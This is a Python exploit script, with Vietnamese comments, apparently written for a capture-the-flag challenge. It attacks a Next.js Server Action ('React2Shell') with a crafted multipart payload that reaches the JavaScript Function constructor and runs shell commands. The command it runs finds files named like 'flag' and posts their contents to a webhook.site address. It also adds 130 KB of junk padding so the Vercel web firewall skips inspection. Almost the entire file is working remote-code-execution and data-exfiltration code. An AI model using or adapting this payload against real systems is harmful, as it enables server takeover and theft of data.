import requests
import random
import string

# 1. URL và config
url = "http://chall.ehax.in:4269/" 
action_id = "7fc5b26191e27c53f8a74e83e3ab54f48edd0dbd"
webhook_url = "https://webhook.site/92d1c753-2019-464b-a435-1ed8d5243f71"

# Thay vì chỉ đọc /flag.txt, lệnh dưới đây tìm mọi file có chữ flag và gửi đi (phòng trường hợp tên file flag bị đổi)
cmd = f"find / -name '*flag*' -exec cat {{}} + | curl -X POST -d @- {webhook_url}"

# Payload JS để gọi hệ điều hành
js_payload = f"import('child_process').then(cp => cp.execSync('{cmd}'))//"

# 2. TẠO DỮ LIỆU RÁC (130 KB) ĐỂ BYPASS WAF INSPECTION LIMIT
print("[*] Đang tạo Junk Data để bypass WAF...")
junk_size = 130 * 1024
junk_data = ''.join(random.choices(string.ascii_letters + string.digits, k=junk_size))

# 3. PAYLOAD BIẾN THỂ (Vercel WAF Bypass)
# Làm rối cấu trúc gọi tới constructor
part0 = (
    '{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
    '"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"'
    + js_payload +
    '","_chunks":"$Q2","_formData":{"get":"$3:\\"$$:constructor:constructor"}}}'
)

files = {
    # Đẩy padding rác lên tham số đầu tiên của multipart form-data
    "junk_padding": (None, junk_data),
    
    # Cấu trúc payload đã được mã hóa lại
    "0": (None, part0),
    "1": (None, '"$@0"'),
    "2": (None, "[]"),
    "3": (None, '{"\\"$$":{}}')
}

headers = {
    "Next-Action": action_id,
    "Origin": "http://chall.ehax.in:4269",
    "Accept": "text/x-component"
}

print(f"[*] Đang gửi Exploit React2Shell (Bypass WAF) tới: {url} ...")
try:
    response = requests.post(url, headers=headers, files=files)
    print(f"[*] Response Status: {response.status_code}")
    print(f"[*] Response Body: {response.text[:150]}")
    
    if response.status_code == 500:
         print("[+] Bypass WAF thành công! Status 500 là hiện tượng bình thường do Server chạy lệnh hệ thống xong sẽ bị crash app.")
         print("[*] Vui lòng kiểm tra lại Webhook!")
    elif response.status_code == 403:
         print("[-] Payload vẫn bị chặn. Bạn hãy kiểm tra lại body trả về.")
         
except Exception as e:
    print("[-] Có lỗi kết nối xảy ra:", e)